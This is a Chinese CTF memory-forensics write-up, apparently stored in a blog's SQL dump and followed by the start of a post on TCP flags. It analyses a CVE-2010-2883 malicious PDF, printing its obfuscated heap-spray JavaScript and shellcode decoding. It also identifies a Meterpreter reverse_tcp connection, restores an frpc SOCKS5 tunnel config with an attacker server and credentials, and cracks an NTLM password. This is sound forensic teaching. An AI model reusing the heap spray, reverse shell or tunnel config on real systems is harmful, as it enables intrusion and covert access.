其中 `aad3b435b51404eeaad3b435b51404ee` 是空 LM 哈希，真正需要破解的是 NTLM：

```text
a06a10e99b2d8d53a7514fd0e73d42e1
```

### 3.2 在线反查

使用 ntlm.pw 的查询接口：

```powershell
Invoke-RestMethod "https://ntlm.pw/api/lookup?hash=a06a10e99b2d8d53a7514fd0e73d42e1"
```

返回：

```text
a06a10e99b2d8d53a7514fd0e73d42e1:hahaha123
```

即明文为 `hahaha123`。

### 3.3 本地复算验证

NTLM 的计算方式是：

```text
NTLM = MD4(UTF-16LE(password))
```

注意这里使用的是 **MD4**，不是 MD5。使用 PyCryptodome 复算：

```python
from Crypto.Hash import MD4

password = "hahaha123"
digest = MD4.new(password.encode("utf-16le")).hexdigest()
print(digest)
```

输出：

```text
a06a10e99b2d8d53a7514fd0e73d42e1
```

与 `hashdump` 中的 `test` 账户 NTLM 完全一致。

### 3.4 LSA Secret 交叉验证

进一步执行：

```powershell
vol -f $IMAGE windows.registry.lsadump > .\usb_analysis\lsadump.txt
```

输出中包含：

```text
DefaultPassword
12 00 00 00 ...
68 00 61 00 68 00 61 00 68 00 61 00 31 00 32 00  h.a.h.a.h.a.1.2.
33 00 00 00 ...
```

按 UTF-16LE 解码：

```python
raw = bytes.fromhex(
    "12 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "
    "68 00 61 00 68 00 61 00 68 00 61 00 31 00 32 00 "
    "33 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00"
    .replace(" ", "")
)
print(raw[16:].decode("utf-16le").rstrip("\x00"))
```

输出：

```text
hahaha123
```

LSA 的 `DefaultPassword` 中同样出现了 `hahaha123`，与 SAM 哈希明文互相印证；这可以作为第一题答案的独立交叉验证。

### 3.5 第一题结论

```text
hahaha123
```

长度为 9，符合题目要求。

---


## 4. 第二题：PDF 漏洞与被控软件完整路径

### 4.1 从内存中导出 `README.pdf`

先用 `windows.filescan` 找到 PDF 的 `_FILE_OBJECT`：

```powershell
vol -f $IMAGE windows.filescan > .\usb_analysis\filescan.txt
```

相关记录：

```text
0x7e4f8d30  \Users\test\Desktop\aaa\README.pdf
0x7e475450  \Users\test\Desktop\aaa\README.pdf
0x7e6e7e80  \Users\test\Desktop\aaa\README.pdf
```

选择其中一个文件对象地址，使用 `windows.dumpfiles` 导出：

```powershell
vol -f $IMAGE -o .\usb_analysis\dump windows.dumpfiles --virtaddr 0x7e4f8d30
```

实际生成：

```text
file.0xfa80032f8d30.0xfa8003257b30.DataSectionObject.README.pdf.dat   49152 字节
file.0xfa80032f8d30.0xfa800315b010.SharedCacheMap.README.pdf.vacb    262144 字节
```

其中 `README.pdf.dat` 是 PDF 的数据段，MD5 为：

```text
3E0D30604AC494894C65BBE0337C8A00
```

### 4.2 使用 PyPDF2 解析 PDF 结构

脚本 `usb_analysis\parse_pdf.py`：

```python
import PyPDF2

path = r"D:\CTF\Test\Items\usb_analysis\dump\file.0xfa80032f8d30.0xfa8003257b30.DataSectionObject.README.pdf.dat"
reader = PyPDF2.PdfReader(path, strict=False)
print("pages", len(reader.pages))
print("metadata", reader.metadata)
print("trailer", reader.trailer)
```

输出关键内容：

```text
pages 1
metadata None
trailer {''/Size'': 15, ''/Root'': IndirectObject(1, 0, ...)}

OBJ (0, 1)
{''/Pages'': IndirectObject(2, 0, ...), ''/Type'': ''/Catalog'',
 ''/OpenAction'': IndirectObject(11, 0, ...),
 ''/AcroForm'': IndirectObject(13, 0, ...)}
```

说明这是一个只有 1 页的 PDF，打开后通过 `/OpenAction` 自动执行对象 11 指定的动作，不需要用户额外点击。

### 4.3 提取字体对象与 JavaScript 对象

由于 PyPDF2 对恶意对象的解析可能不完整，又使用原始字节解析脚本 `usb_analysis\raw_pdf.py` 直接定位 `9 0 obj` 到 `12 0 obj`：

```python
import re, zlib

path = r"D:\CTF\Test\Items\usb_analysis\dump\file.0xfa80032f8d30.0xfa8003257b30.DataSectionObject.README.pdf.dat"
data = open(path, "rb").read()

for n in range(9, 13):
    m = re.search(rb"%d 0 obj" % n, data)
    end = data.find(b"endobj", m.start())
    obj = data[m.start():end + 6]
    s = obj.find(b"stream")
    if s != -1:
        ds = s + 6
        if obj[ds:ds + 2] == b"\r\n":
            ds += 2
        elif obj[ds:ds + 1] in (b"\r", b"\n"):
            ds += 1
        ee = obj.find(b"endstream", ds)
        stream = obj[ds:ee]
        try:
            decoded = zlib.decompress(stream)
            open(f"obj{n}_zlib.bin", "wb").write(decoded)
        except Exception:
            pass
```

得到：

```text
obj10_zlib.bin   65932 字节
obj12_zlib.bin   14917 字节
obj12_js.js       3740 字节
```

检查对象 10（字体对象）：

```python
b = open("obj10_zlib.bin", "rb").read()
print(b"SING" in b)
```

输出：

```text
True
```

对象 10 解压后包含 `SING` 表项。结合 Adobe Reader 9.0 的版本信息，这正是 **CVE-2010-2883** 的典型特征：Adobe Reader 的 CoolType 字体解析器在处理特制的 TrueType `SING` 表时存在栈溢出漏洞。

---


### 4.4 分析 JS 堆喷与 shellcode

对象 12 解压后是一段 JavaScript（`obj12_js.js`）。关键代码结构如下：

```javascript
var gJsXQtGcQhLsFHQTTVeKA = unescape;
var yUKNzNAEQYJcjDPLPMTPuFQRoRZpiQnnjiyOrrQvzQnsgjOsWXzD =
    gJsXQtGcQhLsFHQTTVeKA(''%u4141%u4141%u63a5%u4a80...'');

var iPWAiIzsvvYryFirljRijptLqAklaTqTroPsZfcT =
    gJsXQtGcQhLsFHQTTVeKA("%" + "u" + "0" + "c" + "0" + "c" + "%u" + "0" + "c" + "0" + "c");

while (iPWAiIzsvvYryFirljRijptLqAklaTqTroPsZfcT.length + 20 + 8 < 65536)
    iPWAiIzsvvYryFirljRijptLqAklaTqTroPsZfcT += iPWAiIzsvvYryFirljRijptLqAklaTqTroPsZfcT;

gGUmtdifye = iPWAiIzsvvYryFirljRijptLqAklaTqTroPsZfcT.substring(0, (0x0c0c - 0x24) / 2);
gGUmtdifye += yUKNzNAEQYJcjDPLPMTPuFQRoRZpiQnnjiyOrrQvzQnsgjOsWXzD;
gGUmtdifye += iPWAiIzsvvYryFirljRijptLqAklaTqTroPsZfcT;

fMZSdcnKGbBMovxkxIQpxGGPAuqvPzYrIpmkMIHVRAaWrcIfUtBoumJZjgDbFMGLwirtlqYnPgLGVkFdhgINhrDm =
    gGUmtdifye.substring(0, 65536 / 2);

while (fMZSdcnKGbBMovxkxIQpxGGPAuqvPzYrIpmkMIHVRAaWrcIfUtBoumJZjgDbFMGLwirtlqYnPgLGVkFdhgINhrDm.length < 0x80000)
    fMZSdcnKGbBMovxkxIQpxGGPAuqvPzYrIpmkMIHVRAaWrcIfUtBoumJZjgDbFMGLwirtlqYnPgLGVkFdhgINhrDm +=
        fMZSdcnKGbBMovxkxIQpxGGPAuqvPzYrIpmkMIHVRAaWrcIfUtBoumJZjgDbFMGLwirtlqYnPgLGVkFdhgINhrDm;
```

特征非常明确：

- `%u0c0c` 被反复拼接，形成 `0x0c0c0c0c` 附近的大块堆喷；
- 喷到 `0x80000` 大小，覆盖 `0x0c0c0c0c` 区域；
- 大段 `%uXXXX` 是经过 UTF-16LE 编码的 shellcode；
- `unescape` 负责把 `%uXXXX` 转成字符，最终落到堆喷区域执行。

### 4.5 解码 shellcode

从 `obj12_js.js` 中第一个 `unescape` 别名调用的参数里提取所有 `%uXXXX`，再把每个 16 位码元按小端序还原为字节：

```python
import re

js = open("obj12_js.js", encoding="latin1").read()

# 样本中 unescape 先赋值给 gJsXQtGcQhLsFHQTTVeKA，再通过别名调用
m = re.search(r"gJsXQtGcQhLsFHQTTVeKA\(\s*''(.*?)''\s*\)", js, re.S)
hexes = re.findall(r"%u([0-9a-fA-F]{4})", m.group(1))

data = b"".join(bytes.fromhex(h)[::-1] for h in hexes)
open("shellcode.bin", "wb").write(data)
print(len(data))
```

得到 714 字节的 `shellcode.bin`。开头 4 字节是 `41 41 41 41` 填充，后面是 stager 数据/解码器。

使用 Capstone 反汇编：

```python
from capstone import Cs, CS_ARCH_X86, CS_MODE_32

b = open("shellcode.bin", "rb").read()
md = Cs(CS_ARCH_X86, CS_MODE_32)
for insn in md.disasm(b[0x151:0x151 + 180], 0x151):
    print(f"{insn.address:04x}: {insn.mnemonic} {insn.op_str}")
```

可以看到典型的自定位解码器：

```text
0151: fldz
0153: fnstenv [esp - 0xc]
0157: pop ebp
0158: sub ecx, ecx
015a: mov cl, 0x59
015c: sub ebp, -4
015f: xor dword ptr [ebp + 0x10], esi
0162: add esi, dword ptr [ebp + 0x10]
...
```

`fnstenv` 获取当前 EIP、`pop ebp` 建立基址，是 Metasploit/Meterpreter shellcode 常见的取址方式。shellcode 前部还包含大量 API 哈希和参数结构，结合后续 `windows.netscan` 中 `AcroRd32.exe` 与 `4444` 端口的 ESTABLISHED 连接，可判定为 **Meterpreter reverse_tcp stager**。

### 4.6 `malfind` 验证代码注入

执行：

```powershell
vol -f $IMAGE windows.malfind --pid 1588 > .\usb_analysis\malfind_1588.txt
```

输出中存在多个 `PAGE_EXECUTE_READWRITE` 的可疑 VAD：

```text
PID   Process       Start VPN  End VPN    Protection              Notes
1588  AcroRd32.exe  0xc50000   0xc5ffff   PAGE_EXECUTE_READWRITE  N/A
1588  AcroRd32.exe  0xd00000   0xd1ffff   PAGE_EXECUTE_READWRITE  MZ header
1588  AcroRd32.exe  0x12a0000  0x12d0fff  PAGE_EXECUTE_READWRITE  MZ header
1588  AcroRd32.exe  0x1150000  0x117afff  PAGE_EXECUTE_READWRITE  MZ header
1588  AcroRd32.exe  0x1330000  0x138efff  PAGE_EXECUTE_READWRITE  MZ header
```

其中 `0xc50000` 处的反汇编开头为：

```text
0xc50000: mov esi, 0x33e923d3
0xc50005: fldz
0xc50007: fnstenv [esp - 0xc]
0xc5000b: pop ebp
0xc5000c: sub ecx, ecx
0xc5000e: mov cl, 0x59
0xc50010: sub ebp, -4
0xc50013: xor dword ptr [ebp + 0x10], esi
0xc50016: add esi, dword ptr [ebp + 0x10]
0xc50019: loop 0xc50010
0xc5001b: cld
0xc5001c: call 0xc500b0
0xc50021: pushal
0xc50022: mov ebp, esp
0xc50024: xor edx, edx
0xc50026: mov edx, dword ptr fs:[edx + 0x30]   ; PEB
```

这与 PDF 中的 `%u` shellcode 完全对应：`fnstenv` 定位、循环异或解码、`fs:[0x30]` 遍历 PEB 查找模块，是典型的 Meterpreter 反射注入/加载过程。多个带 `MZ header` 的 RWX 区域则提示存在反射加载的 PE 模块。

---


### 4.7 确定“危险软件”的完整路径

由 `windows.cmdline` 已经得到原始路径：

```text
C:\Program Files (x86)\Adobe\Reader 9.0\Reader\AcroRd32.exe
```

题目要求“包含完整路径的危险软件名字，并去除空格，去除空格后长度为 56”。用 Python 做规范化与长度校验：

```python
path = r"C:\Program Files (x86)\Adobe\Reader 9.0\Reader\AcroRd32.exe"
normalized = path.replace(" ", "")
print(normalized)
print(len(normalized))
```

输出：

```text
C:\ProgramFiles(x86)\Adobe\Reader9.0\Reader\AcroRd32.exe
56
```

因此第二题答案为：

```text
C:\ProgramFiles(x86)\Adobe\Reader9.0\Reader\AcroRd32.exe
```

> 这里的“危险软件”不是后渗透的 `f.exe`，而是被 PDF 漏洞利用、随后被注入 Meterpreter 的宿主程序 `AcroRd32.exe`。`f.exe` 属于第四题的后渗透工具。

---

## 5. 第三题：控制端 `ip:port`

### 5.1 使用 `netscan` 查看活动连接

```powershell
vol -f $IMAGE windows.netscan > .\usb_analysis\netscan.txt
```

关键记录：

```text
Offset      Proto  LocalAddr        LocalPort  ForeignAddr      ForeignPort  State        PID   Owner
0x7e4895a0  TCPv4  192.168.255.131  49166      192.168.31.238   4444         ESTABLISHED  1588  AcroRd32.exe
```

含义：

- `192.168.255.131:49166` 是受害者主机的本地套接字；
- `192.168.31.238:4444` 是远端控制端；
- 状态为 `ESTABLISHED`，说明连接仍然存活；
- 所属进程是 PID 1588 `AcroRd32.exe`，与第二题的恶意 PDF 宿主进程一致。

### 5.2 长度校验与排除项

候选答案：

```text
192.168.31.238:4444
```

长度校验：

```python
s = "192.168.31.238:4444"
print(len(s))  # 19
```

正好是题目要求的 19 个字符。

内存中还存在字符串：

```text
tcp://192.168.65.1:4444
```

但它的纯 `ip:port` 部分是 `192.168.65.1:4444`，长度只有 17，而且 `netscan` 中没有对应的 ESTABLISHED 连接。结合题目的 19 字符长度约束，可以排除。

### 5.3 第三题结论

```text
192.168.31.238:4444
```

---


## 6. 第四题：后渗透工具配置文件溯源

### 6.1 寻找后渗透文件

执行文件对象扫描：

```powershell
vol -f $IMAGE windows.filescan > .\usb_analysis\filescan.txt
```

在 `C:\Users\Public\Music` 下发现两个高度可疑的文件：

```text
0x7e48b340  \Users\Public\Music\f.exe
0x7e4556a0  \Users\Public\Music\c.toml
```

其中：

- `f.exe` 大小约 14 MB，位于用户公共目录，不是系统组件；
- `c.toml` 是 TOML 配置文件，与 `f.exe` 同目录，文件名和扩展名都符合后渗透工具的配置习惯。

内存字符串中还保留了类似 `dir` 的输出：

```text
2023/12/29  16:10        14,151,680 f.exe
```

说明 `f.exe` 的文件大小为 **14,151,680 字节**，与“后渗透工具”的判断一致。

### 6.2 确认 `cmd.exe` 的工作目录

查看 PID 3056（`AcroRd32.exe` 派生的 `cmd.exe`）的句柄：

```powershell
vol -f $IMAGE windows.handles --pid 3056 > .\usb_analysis\handles_3056.txt
```

关键记录：

```text
3056  cmd.exe  0xfa8003361070  0x74  File  0x100020  \Device\HarddiskVolume1\Users\Public\Music
```

该句柄指向的目录是：

```text
C:\Users\Public\Music
```

结合 `f.exe`、`c.toml` 与该目录同处一地，可以说明攻击者是在该目录下操作后渗透工具。

### 6.3 识别 `f.exe` 的类型

对 `f.exe` 所在的内存/镜像做字符串扫描（脚本 `scan_strings.py`、`scan_config.py`），可以直接看到 Go 构建信息和 frp 客户端路径：

```text
Go buildinf:
    go1.20.10
    path    github.com/fatedier/frp/cmd/frpc

config directory, run one frpc service for each file in config directory
write content to frpc config file error: %v
transfer connection to visitor %s error: %v
[ERR] yamux: established stream without inflight SYN (no tracking entry)
```

同时配置文件内容包含 `[common]`、`serverAddr`、`serverPort`、`plugin_socks`、`plugin = "socks5"` 等字段。由此判断：

- `f.exe` 是一个 Go 编译的 **frp 客户端（frpc）**，被重命名为 `f.exe` 以躲避排查；
- 同目录的 `c.toml` 是其 TOML 配置文件；
- 攻击者通过该客户端把受害者主机作为 SOCKS5 代理接入自己的 frp 服务端，实现后渗透流量代理。

### 6.4 从内存中恢复 `c.toml`

先尝试用 Volatility 直接 dump 配置文件：

```powershell
vol -f $IMAGE -o .\usb_analysis\dump_config windows.dumpfiles --virtaddr 0x7e4556a0
```

由于 `c.toml` 的 DataSectionObject 页没有完整缓存，`dumpfiles` 没有生成有效文件。于是改用两条路径恢复：

1. 对关键进程做完整内存转储；
2. 在进程转储和原始 2 GB 镜像中按 `[common]`、`serverAddr`、`serverPort` 等关键字扫描。

进程转储命令：

```powershell
vol -f $IMAGE -o .\usb_analysis\mem1588 windows.memmap --pid 1588 --dump
vol -f $IMAGE -o .\usb_analysis\mem3056 windows.memmap --pid 3056 --dump
```

得到：

```text
mem1588\pid.1588.dmp   850,776,064 字节
mem3056\pid.3056.dmp   284,880,896 字节
```

随后使用 `scan_config.py` 在以下三个文件中扫描：

```text
mem1588\pid.1588.dmp
mem3056\pid.3056.dmp
WIN-T89OD3C9LOC-20231229-081734.raw
```

`scan_config.py` 的核心逻辑：

```python
import re

files = [
    r"D:\CTF\Test\Items\usb_analysis\mem1588\pid.1588.dmp",
    r"D:\CTF\Test\Items\usb_analysis\mem3056\pid.3056.dmp",
    r"D:\CTF\Test\Items\不安全的U盘_3ba0c570fac7eef3e90acc3eaabb5c8d\WIN-T89OD3C9LOC-20231229-081734.raw",
]

pattern = re.compile(
    rb"(?i)(server_addr|server_port|remote_port|\[common\]|frpc|frps|"
    rb"bind_port|token|tcp://|udp://|listen_port|dashboard_port|kdbx|KeePass)"
)

for path in files:
    with open(path, "rb") as f:
        offset = 0
        while True:
            chunk = f.read(8 * 1024 * 1024)
            if not chunk:
                break
            for m in pattern.finditer(chunk):
                start = max(0, m.start() - 600)
                end = min(len(chunk), m.start() + 1200)
                data = chunk[start:end]
                text = " | ".join(
                    x.group().decode("latin1", "ignore")
                    for x in re.finditer(rb"[ -~\r\n\t]{5,}", data)
                )
                print(f"OFF {offset + m.start():x} :: {text[:1800]}")
            offset += len(chunk)
```

---

### 6.5 恢复出的 `c.toml` 内容

扫描在多个位置命中了同一份配置：

```text
PID 1588 转储：0x2c1ad188
PID 3056 转储：0xa5ff188
原始镜像：      0x4d251000
原始镜像：      0x710c7188
```

将命中点前后的可打印字符串按顺序还原，得到完整配置：

```toml
[common]
serverAddr = "118.180.126.13"
serverPort = 6770

[plugin_socks]
type = "tcp"
remote_port = 32124
plugin = "socks5"
plugin_user = "admin"
plugin_passwd = "admin123@qwe"
use_encryption = true
use_compression = true
```

字段解释：

| 字段              | 值               | 含义                                              |
| ----------------- | ---------------- | ------------------------------------------------- |
| `serverAddr`      | `118.180.126.13` | 攻击者 frp 服务端的公网 IP                        |
| `serverPort`      | `6770`           | frp 服务端监听端口                                |
| `[plugin_socks]`  | —                | 定义一个 SOCKS5 插件代理                          |
| `type`            | `tcp`            | 代理类型为 TCP                                    |
| `remote_port`     | `32124`          | 在 frp 服务端上暴露的远端端口，不是服务端监听端口 |
| `plugin`          | `socks5`         | 插件类型为 SOCKS5                                 |
| `plugin_user`     | `admin`          | SOCKS5 用户名                                     |
| `plugin_passwd`   | `admin123@qwe`   | SOCKS5 密码                                       |
| `use_encryption`  | `true`           | 启用加密传输                                      |
| `use_compression` | `true`           | 启用压缩传输                                      |

### 6.6 区分 `serverPort` 与 `remote_port`

题目问的是“攻击者的公网服务器的 ip 地址和监听端口”，对应的是 `[common]` 中的：

```text
serverAddr = "118.180.126.13"
serverPort = 6770
```

而不是：

```text
remote_port = 32124
```

`remote_port = 32124` 是 frp 服务端为这个 SOCKS5 代理额外开放的远端端口，客户端连接服务端的入口仍然是 `serverPort = 6770`。如果误把 `remote_port` 当成监听端口，会得到 `118.180.126.13_32124`，长度 20，与题目要求的 19 不符；而使用 `serverPort` 得到的 `118.180.126.13_6770` 正好是 19 个字符。

### 6.7 长度校验

```python
ip = "118.180.126.13"
port = "6770"
answer = f"{ip}_{port}"
print(answer)
print(len(answer))
```

输出：

```text
118.180.126.13_6770
19
```

### 6.8 第四题结论

```text
118.180.126.13_6770
```

---


## 7. 完整复现命令清单

以下命令按执行顺序排列，可在同一 PowerShell 会话中直接复现。

### 7.1 初始化

```powershell
$IMAGE = "D:\CTF\Test\Items\不安全的U盘_3ba0c570fac7eef3e90acc3eaabb5c8d\WIN-T89OD3C9LOC-20231229-081734.raw"
$OUT   = "D:\CTF\Test\Items\usb_analysis"
New-Item -ItemType Directory -Force $OUT | Out-Null
```

### 7.2 基础取证

```powershell
vol -f $IMAGE windows.pslist            > "$OUT\pslist.txt"
vol -f $IMAGE windows.cmdline           > "$OUT\cmdline.txt"
vol -f $IMAGE windows.netscan           > "$OUT\netscan.txt"
vol -f $IMAGE windows.filescan          > "$OUT\filescan.txt"
vol -f $IMAGE windows.malfind --pid 1588 > "$OUT\malfind_1588.txt"
vol -f $IMAGE windows.handles --pid 3056 > "$OUT\handles_3056.txt"
vol -f $IMAGE windows.registry.hashdump  > "$OUT\hashdump.txt"
vol -f $IMAGE windows.registry.lsadump   > "$OUT\lsadump.txt"
vol -f $IMAGE windows.userassist         > "$OUT\userassist.txt"
```

### 7.3 导出 PDF

```powershell
vol -f $IMAGE -o "$OUT\dump" windows.dumpfiles --virtaddr 0x7e4f8d30
```

### 7.4 进程内存转储

```powershell
vol -f $IMAGE -o "$OUT\mem1588" windows.memmap --pid 1588 --dump
vol -f $IMAGE -o "$OUT\mem3056" windows.memmap --pid 3056 --dump
```

### 7.5 PDF 与 shellcode 分析

```powershell
python "$OUT\parse_pdf.py"
python "$OUT\raw_pdf.py"
```

随后执行本文 4.5 节的 Python 片段生成 `shellcode.bin`，再用 Capstone 反汇编。

### 7.6 配置扫描

```powershell
python "$OUT\scan_config.py" > "$OUT\config_hits.txt"
python "$OUT\show_config.py"
```

### 7.7 路径长度校验

```powershell
python -c "p=r''C:\Program Files (x86)\Adobe\Reader 9.0\Reader\AcroRd32.exe''.replace('' '',''''); print(p); print(len(p))"
```

### 7.8 答案长度校验

```powershell
python -c "print(len(''192.168.31.238:4444'')); print(len(''118.180.126.13_6770''))"
```

输出：

```text
19
19
```

---

## 8. 关键脚本说明

| 脚本                | 作用                                                         |
| ------------------- | ------------------------------------------------------------ |
| `parse_pdf.py`      | 用 PyPDF2 解析 PDF 对象、trailer、`/OpenAction`              |
| `raw_pdf.py`        | 绕过 PyPDF2，直接按 `obj`/`stream` 字节解析对象 9–12，并 zlib 解压 |
| `scan_strings.py`   | 对 PID 1588/3056 转储提取 ASCII/UTF-16LE 字符串，过滤 IP、EXE、路径等关键字 |
| `scan_config.py`    | 在 PID 转储和原始镜像中扫描 `[common]`、`serverAddr`、`serverPort`、`frpc`、`tcp://` 等关键字，输出上下文 |
| `show_config.py`    | 在已知偏移附近打印可打印字符串，用于还原 `c.toml` 完整内容   |
| `scan_exe_paths.py` | 全盘/全内存提取 `.exe` 完整路径，去除空格后按长度筛选，用于验证第二题 |

`scan_exe_paths.py` 的关键逻辑：

```python
import re

# ASCII 路径
apat = re.compile(rb"[A-Za-z]:[\\/][^\x00\r\n\"<>|]{3,220}?\.exe", re.I)
# UTF-16LE 路径
upat = re.compile(rb"(?:[A-Za-z]\x00:\x00[\\/]\x00)(?:[^\x00\r\n\"<>|]\x00){3,220}?(?:\.\x00e\x00x\x00e\x00)", re.I)

for m in apat.finditer(chunk):
    s = m.group().decode("latin1", "ignore")
    norm = re.sub(r"\s+", "", s)
    if 50 <= len(norm) <= 62:
        print(s, norm, len(norm))
```

该脚本在 PID 1588 转储的 `0x84bb1` 偏移直接命中：

```text
C:\Program Files (x86)\Adobe\Reader 9.0\Reader\AcroRd32.exe
C:\ProgramFiles(x86)\Adobe\Reader9.0\Reader\AcroRd32.exe
56
```

这不仅验证了第二题答案，也说明该路径确实来自被控进程自身的命令行/内存，而不是猜测。

---

## 9. 失陷指标（IOC）汇总

### 9.1 文件

```text
C:\Users\test\Desktop\aaa\README.pdf
C:\Users\test\Desktop\aaa\DumpIt.exe          （取证工具，非恶意）
C:\Users\Public\Music\f.exe                    （frpc 客户端，后渗透工具）
C:\Users\Public\Music\c.toml                   （frpc 配置）
```

### 9.2 进程

```text
PID 1588  AcroRd32.exe  ← 打开恶意 PDF，被注入 Meterpreter
PID 2400  cmd.exe       ← AcroRd32 派生，已退出
PID 3056  cmd.exe       ← AcroRd32 派生，工作目录 C:\Users\Public\Music
```

### 9.3 网络

```text
192.168.255.131:49166 -> 192.168.31.238:4444   ESTABLISHED  PID 1588
118.180.126.13:6770                            frp 服务端监听
118.180.126.13:32124                           frp 暴露的 SOCKS5 远端端口
```

### 9.4 凭据

```text
test : hahaha123
NTLM : a06a10e99b2d8d53a7514fd0e73d42e1
```

### 9.5 内存位置

| 对象                           | 位置                       |
| ------------------------------ | -------------------------- |
| `README.pdf` 文件对象          | `0x7e4f8d30`               |
| `f.exe` 文件对象               | `0x7e48b340`               |
| `c.toml` 文件对象              | `0x7e4556a0`               |
| `c.toml` 内容（PID 1588 转储） | `0x2c1ad188`               |
| `c.toml` 内容（PID 3056 转储） | `0xa5ff188`                |
| `c.toml` 内容（原始镜像）      | `0x4d251000`、`0x710c7188` |

---

## 10. 踩坑与排查记录

### 10.1 NTLM 不是 MD5

第一次尝试用 `hashlib.md5(password.encode("utf-16le"))` 计算 `hahaha123`，结果与 SAM 哈希不一致。原因是：

```text
NTLM = MD4(UTF-16LE(password))
```

改用 `Crypto.Hash.MD4` 后得到 `a06a10e99b2d8d53a7514fd0e73d42e1`，与 `hashdump` 完全一致。这个细节在做 Windows 凭据题时很容易出错。

### 10.2 `dumpfiles` 对 `c.toml` 没有输出

对 `c.toml` 执行：

```powershell
vol -f $IMAGE windows.dumpfiles --virtaddr 0x7e4556a0
```

输出为空。原因是该文件的 DataSectionObject 页在内存镜像中没有完整缓存，Volatility 无法按文件对象直接还原。

解决办法：

1. 用 `windows.memmap --pid 1588 --dump` 和 `--pid 3056 --dump` 导出进程完整内存；
2. 在进程转储和原始镜像中扫描 `[common]`、`serverAddr`、`serverPort` 等关键字；
3. 在命中偏移前后提取可打印字符串，按行还原配置。

最终在同一份镜像的 PID 1588、PID 3056 以及原始镜像的多个位置都找到了相同的配置内容，互相印证，排除了偶然字符串的可能。

### 10.3 `windows.consoles` 在 Windows 7 上不支持

尝试执行：

```powershell
vol -f $IMAGE windows.consoles
```

报错：

```text
NotImplementedError: This version of Windows is not supported: 6.1 15.7601!
```

`windows.cmdscan` 也没有输出。因此没有依赖控制台历史，而是通过 `windows.handles`、`windows.filescan`、内存字符串和 `c.toml` 内容来还原攻击者的操作目录与后渗透配置。

### 10.4 `192.168.65.1:4444` 是干扰项

内存字符串中出现了：

```text
tcp://192.168.65.1:4444
```

但它不满足题目“19 字符”的约束，也没有对应的 ESTABLISHED 连接。第三题应以 `windows.netscan` 中的实际连接为准：

```text
192.168.31.238:4444
```

### 10.5 `remote_port` 不是 `serverPort`

`c.toml` 中有两个端口：

```text
serverPort  = 6770
remote_port = 32124
```

题目问“攻击者公网服务器的 IP 和监听端口”，对应的是 `serverPort = 6770`。`remote_port = 32124` 是 frp 服务端为 SOCKS5 代理额外开放的端口。用 `6770` 得到的答案长度 19；用 `32124` 得到的长度 20，不符合题目约束。

### 10.6 第二题不是 `f.exe`

`f.exe` 是第四题的后渗透工具，虽然也在受害者机器上，但它不是“导致小明点击 PDF 后被控”的直接宿主。第二题要求的是被 PDF 漏洞利用并注入 Meterpreter 的程序：

```text
C:\Program Files (x86)\Adobe\Reader 9.0\Reader\AcroRd32.exe
```

去空格后长度 56，与题目完全吻合。

---

## 11. 最终答案校验

```python
answers = {
    "Q1": "hahaha123",
    "Q2": r"C:\Program Files (x86)\Adobe\Reader 9.0\Reader\AcroRd32.exe".replace(" ", ""),
    "Q3": "192.168.31.238:4444",
    "Q4": "118.180.126.13_6770",
}

expected_lengths = {
    "Q1": 9,
    "Q2": 56,
    "Q3": 19,
    "Q4": 19,
}

for key, value in answers.items():
    print(key, value, len(value), "OK" if len(value) == expected_lengths[key] else "FAIL")
```

输出：

```text
Q1 hahaha123 9 OK
Q2 C:\ProgramFiles(x86)\Adobe\Reader9.0\Reader\AcroRd32.exe 56 OK
Q3 192.168.31.238:4444 19 OK
Q4 118.180.126.13_6770 19 OK
```

| 题号   | 答案                                                         |
| ------ | ------------------------------------------------------------ |
| 第一题 | **`hahaha123`**                                              |
| 第二题 | **`C:\ProgramFiles(x86)\Adobe\Reader9.0\Reader\AcroRd32.exe`** |
| 第三题 | **`192.168.31.238:4444`**                                    |
| 第四题 | **`118.180.126.13_6770`**                                    |

---

## 12. 总结

本题的完整攻击链如下：

1. 小明在 `C:\Users\test\Desktop\aaa\README.pdf` 打开了一个利用 **CVE-2010-2883** 的恶意 PDF；
2. Adobe Reader 9.0 的 `AcroRd32.exe` 在处理 PDF 内嵌的 `SING` 字体表时触发漏洞；
3. PDF 中的 JavaScript 使用 `%u0c0c` 进行堆喷，并执行 `%uXXXX` 编码的 Meterpreter reverse_tcp shellcode；
4. `AcroRd32.exe`（PID 1588）被注入后，与 `192.168.31.238:4444` 建立 ESTABLISHED 连接；
5. 攻击者通过 `AcroRd32.exe` 派生 `cmd.exe`，在 `C:\Users\Public\Music` 下投放 `f.exe`（frpc）和 `c.toml`；
6. `c.toml` 指向攻击者的公网 frp 服务端 `118.180.126.13:6770`，并在服务端暴露 SOCKS5 代理端口 `32124`；
7. `test` 账户的密码为 `hahaha123`，其 NTLM 哈希为 `a06a10e99b2d8d53a7514fd0e73d42e1`。

四道题的答案均可由内存镜像中的独立证据复现，且全部满足题目给出的长度约束。

Powered by DeepSeek V4.1 Flash','2024 数信杯 · 内存取证「不安全的U盘」WriteUp 题目类型：Windows 内存取证 / PDF 漏洞分析 / 后渗透配置溯源 检材： WIN T89OD3C9LOC 20231229 081734.raw 检材大小：2,147',ARRAY['writeup']::text[],'published','2026-10-22',77) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (17,'从零开始的网络安全学习之路-3-网络协议基础-中','从零开始的网络安全学习之路 - 3 网络协议基础（中）','在上一篇文章中，我们通过 IP 协议解决了“如何找到目标机器”的问题。但一台服务器上同时运行着 Web 服务（80/443）、SSH（22）、数据库（3306），数据包到底该交给谁？这就轮到传输层（TCP/UDP）和端口出场了。

但在黑客眼里，TCP 的三次握手不仅是建立连接的规范，更是探测资产、识别防火墙、甚至发动拒绝服务攻击（DoS）的绝佳武器。


在 TCP 报文的头部，有 6 个非常重要的控制位（也叫标志位，Flags）。它们只占 1 个比特（0 或 1），但却掌控着整个 TCP 连接的生杀大权。

对于日常开发，我们只需要知道 TCP 会自动保证数据到达；但在漏洞挖掘和网络攻防中，我们几乎所有的探测手段，都是通过人为篡改这些标志位来实现的。以下是最核心的四个标志位及其在攻防中的真实含义：

| 标志位 | 全称 | 官方定义 | 攻防视角的本质 |
| --- | --- | --- | --- |
| **SYN** | Synchronize | 发起一个新连接，同步序列号。 | **“敲门砖”**。用于探测目标主机的端口是否存活。 |
| **ACK** | Acknowledgment | 确认收到数据，序列号有效。 | **“点头”**。证明我收到了你的包，通常与 SYN 或 FIN 组合使用。 |
